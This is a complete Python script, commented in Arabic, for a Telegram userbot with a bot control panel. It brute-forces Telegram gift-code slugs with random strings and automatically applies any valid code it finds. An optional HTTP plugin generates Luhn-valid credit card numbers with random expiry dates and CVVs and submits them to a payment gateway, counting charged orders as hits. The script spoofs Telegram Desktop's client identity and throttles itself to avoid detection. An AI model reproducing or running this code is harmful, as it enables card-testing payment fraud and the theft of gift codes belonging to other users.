# -*- coding: utf-8 -*-
"""
Userbot Checker + Control Panel — نسخة كاملة بملف واحد
API: 2040 (Telegram Desktop)
التثبيت:  pip install aiogram telethon aiohttp
التشغيل:  python app.py
"""
import asyncio, logging, os, random, sqlite3, string, threading, time
from datetime import date
from types import SimpleNamespace

import aiohttp
from aiohttp import web
from aiogram import Bot, Dispatcher, F, Router
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State as FState, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (BufferedInputFile, CallbackQuery, InlineKeyboardButton,
                           InlineKeyboardMarkup, Message)
from telethon import TelegramClient, errors
from telethon.sessions import StringSession

# ======================= عدّل من هنا فقط =======================
API_ID        = 2040                                  # Telegram Desktop الرسمي
API_HASH      = "b18441a1ff607e10a989891a5462e627"    # Telegram Desktop الرسمي
SESSION_STR   = ""                    # خله فارغ أول مرة → يسألك رقم + كود، وبعدها يجيك بالرسائل المحفوظة

CONTROL_TOKEN = ""                    # توكن بوت التحكم من @BotFather
ADMINS        = []                    # [123456789] آيديك الرقمي

CHECK_PLUGIN  = "giftcode"            # giftcode | redeem_bot | http
AUTO_APPLY    = True                  # تفعيل الهدية تلقائياً عند الإصابة
REDEEM_BOT    = ""                    # بوت الشحن لو الوضع redeem_bot

DEFAULT_DELAY  = 10                   # ثانية بين كل فحص
DEFAULT_JITTER = 4                    # عشوائية إضافية ±
HOURLY_CAP     = 120                  # أقصى فحص بالساعة
QUIET_START    = 3                    # توقف ليلي من
QUIET_END      = 9                    # إلى
FLOOD_SAFETY   = 1.15                 # هامش فوق FloodWait

PRINT_SESSION_ON_START = True         # يطبع السيزون ويرسله للرسائل المحفوظة عند التشغيل

RANDOM_LEN    = 24                    # طول الكود العشوائي
GATEWAY_URL     = ""                  # لو CHECK_PLUGIN = http
GATEWAY_PAYLOAD = "card={card}&mm={mm}&yy={yy}&cvv={cvv}"
SUCCESS_KW = ["نجاح", "تم الشحن", "success", "done", "received"]
DEAD_KW    = ["مستخدم", "منتهي", "invalid", "used", "expired"]

DB_PATH = "checker.db"
PORT    = int(os.getenv("PORT", "8080"))   # للاستضافة فقط
# ===============================================================

# بيانات الجهاز (تطابق Telegram Desktop)
DEVICE = dict(
    device_model="Desktop",
    system_version="Windows 10",
    app_version="3.4.3 x64",
    lang_code="en",
    system_lang_code="en-US",
)

RANDOM_ALPHABET = string.ascii_letters + string.digits
PLUGINS = ("giftcode", "redeem_bot", "http")
log = logging.getLogger("app")

# ----------------------------- SESSION helpers -----------------------------
def session_string(client) -> str:
    try:
        return client.session.save()
    except Exception:
        return ""

async def send_session_to_saved(client) -> str:
    """يطبع السيزون بالكونسول ويرسله للرسائل المحفوظة."""
    s = session_string(client)
    log.info("SESSION_STR = %s", s)
    try:
        await client.send_message(
            "me",
            f"🔑 SESSION_STR:\n{s}\n\nAPI_ID: {API_ID}\nAPI_HASH: {API_HASH}")
        log.info("تم إرسال السيزون إلى الرسائل المحفوظة")
    except Exception as e:
        log.warning("تعذّر الإرسال للرسائل المحفوظة: %s", e)
    return s

# ----------------------------- DB -----------------------------
class DB:
    def __init__(self, path):
        self.c = sqlite3.connect(path, check_same_thread=False)
        self.c.row_factory = sqlite3.Row
        self.lock = threading.Lock()
        with self.lock, self.c:
            self.c.executescript("""
            CREATE TABLE IF NOT EXISTS cards(
              id INTEGER PRIMARY KEY AUTOINCREMENT,
              payload TEXT NOT NULL UNIQUE,
              source TEXT DEFAULT 'user',
              status TEXT DEFAULT 'pending',
              detail TEXT DEFAULT '',
              ts INTEGER, checked_at INTEGER
            );
            CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT);
            CREATE TABLE IF NOT EXISTS hits(
              id INTEGER PRIMARY KEY AUTOINCREMENT,
              payload TEXT, detail TEXT, ts INTEGER
            );
            """)

    def get(self, k, d=None):
        with self.lock:
            r = self.c.execute("SELECT value FROM settings WHERE key=?", (k,)).fetchone()
        return r["value"] if r else d

    def set(self, k, v):
        with self.lock, self.c:
            self.c.execute("INSERT INTO settings(key,value) VALUES(?,?) "
                           "ON CONFLICT(key) DO UPDATE SET value=excluded.value", (k, str(v)))

    def add_cards(self, items, source="user"):
        n = 0
        with self.lock, self.c:
            for it in items:
                it = it.strip()
                if not it:
                    continue
                cur = self.c.execute(
                    "INSERT OR IGNORE INTO cards(payload,source,ts) VALUES(?,?,?)",
                    (it, source, int(time.time())))
                n += cur.rowcount
        return n

    def next_pending(self):
        with self.lock, self.c:
            r = self.c.execute("SELECT id,payload FROM cards WHERE status='pending' "
                               "ORDER BY id LIMIT 1").fetchone()
            if not r:
                return None
            self.c.execute("UPDATE cards SET status='running' WHERE id=?", (r["id"],))
        return r["payload"]

    def mark(self, payload, status, detail=""):
        with self.lock, self.c:
            self.c.execute("UPDATE cards SET status=?, detail=?, checked_at=? WHERE payload=?",
                           (status, detail[:300], int(time.time()), payload))

    def add_hit(self, payload, detail=""):
        with self.lock, self.c:
            self.c.execute("INSERT INTO hits(payload,detail,ts) VALUES(?,?,?)",
                           (payload, detail[:300], int(time.time())))

    def stats(self):
        with self.lock:
            rows = self.c.execute("SELECT status, COUNT(*) n FROM cards GROUP BY status").fetchall()
        d = {r["status"]: r["n"] for r in rows}
        return {"pending": d.get("pending", 0) + d.get("running", 0),
                "done": sum(v for k, v in d.items() if k not in ("pending", "running")),
                "hits": d.get("hit", 0) + d.get("used", 0) + d.get("expired", 0),
                "all": sum(d.values())}

    def checked_last_hour(self):
        with self.lock:
            r = self.c.execute("SELECT COUNT(*) c FROM cards WHERE checked_at > ?",
                               (int(time.time()) - 3600,)).fetchone()
        return r["c"]

    def recent(self, limit=10):
        with self.lock:
            return self.c.execute("SELECT payload,status,detail FROM cards "
                                  "WHERE status NOT IN ('pending','running') "
                                  "ORDER BY checked_at DESC LIMIT ?", (limit,)).fetchall()

    def hits_text(self):
        with self.lock:
            rows = self.c.execute("SELECT payload,detail FROM hits ORDER BY id").fetchall()
        return "\n".join(f"{r['payload']} | {r['detail']}" for r in rows) or "لا توجد إصابات بعد"

    def reset_running(self):
        with self.lock, self.c:
            self.c.execute("UPDATE cards SET status='pending' WHERE status='running'")

# ----------------------------- STATE -----------------------------
class State:
    def __init__(self, db):
        self.db = db
        defaults = {"running": "0", "random_mode": "1",
                    "delay": DEFAULT_DELAY, "jitter": DEFAULT_JITTER,
                    "hourly_cap": HOURLY_CAP, "plugin": CHECK_PLUGIN}
        for k, v in defaults.items():
            if db.get(k) is None:
                db.set(k, v)

    running     = property(lambda s: s.db.get("running") == "1",     lambda s, v: s.db.set("running", "1" if v else "0"))
    random_mode = property(lambda s: s.db.get("random_mode") == "1", lambda s, v: s.db.set("random_mode", "1" if v else "0"))
    delay       = property(lambda s: float(s.db.get("delay")),       lambda s, v: s.db.set("delay", float(v)))
    jitter      = property(lambda s: float(s.db.get("jitter")),      lambda s, v: s.db.set("jitter", float(v)))
    hourly_cap  = property(lambda s: int(s.db.get("hourly_cap")),    lambda s, v: s.db.set("hourly_cap", int(v)))
    plugin      = property(lambda s: s.db.get("plugin"),             lambda s, v: s.db.set("plugin", v))

# ----------------------------- GENERATORS -----------------------------
def luhn_digit(partial: str) -> str:
    total = 0
    for i, ch in enumerate(partial[::-1]):
        d = int(ch)
        if i % 2 == 0:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return str((10 - total % 10) % 10)

def gen_card_line() -> str:
    prefix = str(random.randint(4, 6)) + "".join(str(random.randint(0, 9)) for _ in range(5))
    body = prefix + "".join(str(random.randint(0, 9)) for _ in range(16 - len(prefix) - 1))
    num = body + luhn_digit(body)
    return (f"{num}|{random.randint(1, 12):02d}|{str(date.today().year + random.randint(0, 5))[-2:]}"
            f"|{random.randint(0, 999):03d}")

def gen_random() -> str:
    if CHECK_PLUGIN == "http":
        return gen_card_line()
    return "".join(random.choice(RANDOM_ALPHABET) for _ in range(RANDOM_LEN))

def slug_of(payload: str) -> str:
    return payload.strip().rstrip("/").split("/")[-1]

# ----------------------------- CHECK PLUGINS -----------------------------
try:
    from telethon.tl.functions.payments import CheckGiftCodeRequest, ApplyGiftCodeRequest
except ImportError:
    CheckGiftCodeRequest = ApplyGiftCodeRequest = None

async def check_giftcode(client, payload):
    if CheckGiftCodeRequest is None:
        raise RuntimeError("حدّث Telethon: pip install -U telethon")
    slug = slug_of(payload)
    try:
        info = await client(CheckGiftCodeRequest(slug=slug))
    except errors.RPCError as e:
        m = str(e)
        if "GIFT_SLUG_EXPIRED" in m:
            return "expired", "منتهي الصلاحية"
        if "GIFT_SLUG_INVALID" in m:
            return "dead", "slug غير موجود"
        raise
    days = getattr(info, "days", 0) or 0
    used = getattr(info, "used_date", None)
    frm  = getattr(info, "from_id", None)
    detail = f"days={days} from={frm}{' USED' if used else ' FRESH'}"
    if used:
        return "used", detail
    if AUTO_APPLY and ApplyGiftCodeRequest:
        try:
            await client(ApplyGiftCodeRequest(slug=slug))
            detail += " | APPLIED ✅"
        except errors.RPCError as e:
            detail += f" | apply_fail:{e}"
    return "hit", detail

async def check_redeem_bot(client, payload):
    if not REDEEM_BOT:
        return "error", "REDEEM_BOT غير مضبوط"
    bot = await client.get_entity(REDEEM_BOT)
    sent = await client.send_message(bot, payload.strip())
    for _ in range(20):
        await asyncio.sleep(2)
        for m in await client.get_messages(bot, limit=5):
            if m.id > sent.id and not m.out:
                t = (m.raw_text or "").lower()
                if any(k in t for k in SUCCESS_KW):
                    return "hit", t[:200]
                if any(k in t for k in DEAD_KW):
                    return "dead", t[:200]
    return "timeout", "لا رد من البوت"

async def check_http(client, payload):
    num, mm, yy, cvv = (payload.split("|") + ["", "", ""])[:4]
    data = GATEWAY_PAYLOAD.format(card=num, mm=mm, yy=yy, cvv=cvv)
    async with aiohttp.ClientSession() as s:
        async with s.post(GATEWAY_URL, data=data, ssl=False,
                          timeout=aiohttp.ClientTimeout(total=25)) as r:
            t = (await r.text()).lower()
    if any(k in t for k in ("charged", "thank you", "order placed")):
        return "hit", "charged"
    return "dead", t[:120]

CHECKS = {"giftcode": check_giftcode, "redeem_bot": check_redeem_bot, "http": check_http}

# ----------------------------- RUNNER -----------------------------
def quiet_hours():
    return QUIET_START <= time.localtime().tm_hour < QUIET_END

class Runner:
    def __init__(self, client, db, state, notify):
        self.client, self.db, self.state, self.notify = client, db, state, notify
        self.flood = 0

    async def loop(self):
        while True:
            try:
                if not self.state.running:
                    await asyncio.sleep(1); continue
                if quiet_hours():
                    await asyncio.sleep(60); continue
                if self.db.checked_last_hour() >= self.state.hourly_cap:
                    await asyncio.sleep(30); continue

                payload = self.db.next_pending()
                if payload is None:
                    if self.state.random_mode:
                        self.db.add_cards([gen_random()], source="random"); continue
                    await asyncio.sleep(3); continue

                await self.process(payload)
                await asyncio.sleep(self.state.delay + random.uniform(0, self.state.jitter))

            except errors.FloodWaitError as e:
                wait = int(e.seconds * FLOOD_SAFETY) + 5
                self.flood += 1
                self.state.hourly_cap = max(20, int(self.state.hourly_cap * 0.8))
                await self.notify(f"⏳ FloodWait {e.seconds}s — إيقاف {wait}s\n"
                                  f"السقف الجديد/ساعة: {self.state.hourly_cap}")
                await asyncio.sleep(wait)
            except Exception:
                log.exception("loop error")
                await asyncio.sleep(5)

    async def process(self, payload):
        fn = CHECKS.get(self.state.plugin, check_giftcode)
        status, detail = await fn(self.client, payload)
        self.db.mark(payload, status, detail)
        if status in ("hit", "used", "expired"):
            self.db.add_hit(payload, f"{status} | {detail}")
            await self.notify(f"🎯 {status.upper()}\n{payload}\n{detail}")

async def spam_status(client):
    bot = await client.get_entity("SpamBot")
    await client.send_message(bot, "/start")
    await asyncio.sleep(4)
    m = await client.get_messages(bot, limit=1)
    return m[0].raw_text if m else "ما وصل رد"

# ----------------------------- CONTROL PANEL -----------------------------
class AddCards(StatesGroup):
    waiting = FState()

DELAYS = [5, 10, 15, 20, 30, 60, 120]
CAPS   = [30, 60, 120, 240, 480]

def admin_ok(uid):
    return not ADMINS or uid in ADMINS

def kb(st):
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=("⏸ إيقاف" if st.running else "▶️ تشغيل"), callback_data="toggle")],
        [InlineKeyboardButton(text=f"🎲 عشوائي: {'ON' if st.random_mode else 'OFF'}", callback_data="rnd")],
        [InlineKeyboardButton(text=f"⏱ تأخير: {st.delay:.0f}s", callback_data="delay"),
         InlineKeyboardButton(text=f"🛡 سقف/ساعة: {st.hourly_cap}", callback_data="cap")],
        [InlineKeyboardButton(text=f"🔌 المكوّن: {st.plugin}", callback_data="plugin")],
        [InlineKeyboardButton(text="➕ حقن كروت", callback_data="add")],
        [InlineKeyboardButton(text="📊 إحصائيات", callback_data="stats"),
         InlineKeyboardButton(text="📤 تصدير", callback_data="export")],
        [InlineKeyboardButton(text="🧾 آخر النتائج", callback_data="last")],
        [InlineKeyboardButton(text="🔑 إرسال السيزون", callback_data="sess")],
        [InlineKeyboardButton(text="👤 حالة الحساب", callback_data="me"),
         InlineKeyboardButton(text="🛡 SpamBot", callback_data="spam"),
         InlineKeyboardButton(text="🔄 اتصال", callback_data="reconnect")],
    ])

def panel(ctx):
    st, s = ctx.state, ctx.db.stats()
    return (f"🎛 لوحة التحكم\n"
            f"الحالة: {'يعمل ▶️' if st.running else 'متوقف ⏸'}\n"
            f"الوضع: {'عشوائي 🎲' if st.random_mode else 'يدوي 📥'}\n"
            f"التأخير: {st.delay:.0f}s ±{st.jitter:.0f}s | سقف/ساعة: {st.hourly_cap}\n"
            f"المكوّن: {st.plugin} | FloodWaits: {ctx.runner.flood}\n\n"
            f"بالانتظار: {s['pending']}\nمفحوص: {s['done']}\nإصابات: {s['hits']}\n"
            f"آخر ساعة: {ctx.db.checked_last_hour()}")

def create_router(ctx):
    r = Router()

    @r.message(Command("start", "panel"))
    async def start(m: Message):
        if admin_ok(m.from_user.id):
            await m.answer(panel(ctx), reply_markup=kb(ctx.state))

    @r.message(Command("run"))
    async def run_cmd(m: Message):
        if admin_ok(m.from_user.id):
            ctx.state.running = True
            await m.answer("▶️ اشتغل", reply_markup=kb(ctx.state))

    @r.message(Command("stop"))
    async def stop_cmd(m: Message):
        if admin_ok(m.from_user.id):
            ctx.state.running = False
            await m.answer("⏸ توقف", reply_markup=kb(ctx.state))

    @r.message(Command("session"))
    async def session_cmd(m: Message):
        if not admin_ok(m.from_user.id):
            return
        await send_session_to_saved(ctx.client)
        await m.answer("📩 السيزون أُرسل للرسائل المحفوظة.")

    @r.callback_query()
    async def actions(cq: CallbackQuery, state: FSMContext):
        if not admin_ok(cq.from_user.id):
            return await cq.answer("غير مصرح", show_alert=True)
        d, st = cq.data, ctx.state

        if d == "toggle":
            st.running = not st.running
        elif d == "rnd":
            st.random_mode = not st.random_mode
        elif d == "delay":
            i = DELAYS.index(st.delay) if st.delay in DELAYS else 0
            st.delay = DELAYS[(i + 1) % len(DELAYS)]
        elif d == "cap":
            i = CAPS.index(st.hourly_cap) if st.hourly_cap in CAPS else 0
            st.hourly_cap = CAPS[(i + 1) % len(CAPS)]
        elif d == "plugin":
            st.plugin = PLUGINS[(PLUGINS.index(st.plugin) + 1) % len(PLUGINS)]
        elif d == "add":
            await state.set_state(AddCards.waiting)
            return await cq.message.answer("أرسل الكروت سطر لكل كرت، أو ارفع ملف .txt")
        elif d == "export":
            await cq.answer()
            return await cq.message.answer_document(
                BufferedInputFile(ctx.db.hits_text().encode(), filename="hits.txt"))
        elif d == "last":
            rows = ctx.db.recent(10)
            await cq.answer()
            return await cq.message.answer(
                "\n".join(f"{x['payload']} → {x['status']}" for x in rows) or "لا نتائج بعد")
        elif d == "sess":
            s = session_string(ctx.client)
            await cq.answer("تم")
            try:
                await ctx.client.send_message(
                    "me", f"🔑 SESSION_STR:\n{s}\n\nAPI_ID: {API_ID}\nAPI_HASH: {API_HASH}")
                return await cq.message.answer("📩 أرسلته للرسائل المحفوظة بحسابك.")
            except Exception as e:
                return await cq.message.answer(f"فشل الإرسال: {e}\n\n{s}")
        elif d == "me":
            me = ctx.me
            await cq.answer()
            return await cq.message.answer(
                f"👤 {me.first_name} | @{me.username} | id={me.id}\n"
                f"الاتصال: {'متصل' if ctx.client.is_connected() else 'منقطع'}")
        elif d == "spam":
            await cq.answer("أفحص...")
            return await cq.message.answer((await spam_status(ctx.client))[:3500])
        elif d == "reconnect":
            await ctx.client.disconnect()
            await ctx.client.connect()
            await cq.answer("تم")

        await cq.message.edit_text(panel(ctx), reply_markup=kb(ctx.state))
        await cq.answer()

    @r.message(AddCards.waiting, F.document)
    async def add_file(m: Message, state: FSMContext):
        f = await m.bot.download(m.document)
        n = ctx.db.add_cards(f.read().decode("utf-8", "ignore").splitlines())
        await state.clear()
        await m.answer(f"✅ أُضيف {n} كرت", reply_markup=kb(ctx.state))

    @r.message(AddCards.waiting)
    async def add_text(m: Message, state: FSMContext):
        n = ctx.db.add_cards(m.text.splitlines())
        await state.clear()
        await m.answer(f"✅ أُضيف {n} كرت", reply_markup=kb(ctx.state))

    return r

# ----------------------------- HEALTH -----------------------------
async def serve_health():
    async def ok(_):
        return web.Response(text="ok")
    app = web.Application()
    app.router.add_get("/", ok)
    app.router.add_get("/health", ok)
    runner = web.AppRunner(app)
    await runner.setup()
    await web.TCPSite(runner, "0.0.0.0", PORT).start()

# ----------------------------- MAIN -----------------------------
async def main():
    logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
    db = DB(DB_PATH); db.reset_running()
    state = State(db)
    bot = Bot(CONTROL_TOKEN)

    client = TelegramClient(StringSession(SESSION_STR), API_ID, API_HASH, **DEVICE)
    await client.connect()
    if not await client.is_user_authorized():
        log.warning("الجلسة فارغة — تسجيل دخول تفاعلي (رقم + كود)")
        await client.start()
    me = await client.get_me()

    if PRINT_SESSION_ON_START:
        await send_session_to_saved(client)

    ctx = SimpleNamespace(db=db, state=state, bot=bot, client=client, me=me)

    async def notify(text):
        for a in ADMINS:
            try:
                await bot.send_message(a, text)
            except Exception:
                pass

    ctx.runner = Runner(client, db, state, notify)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(create_router(ctx))

    await asyncio.gather(dp.start_polling(bot), ctx.runner.loop(), serve_health())

if __name__ == "__main__":
    asyncio.run(main())
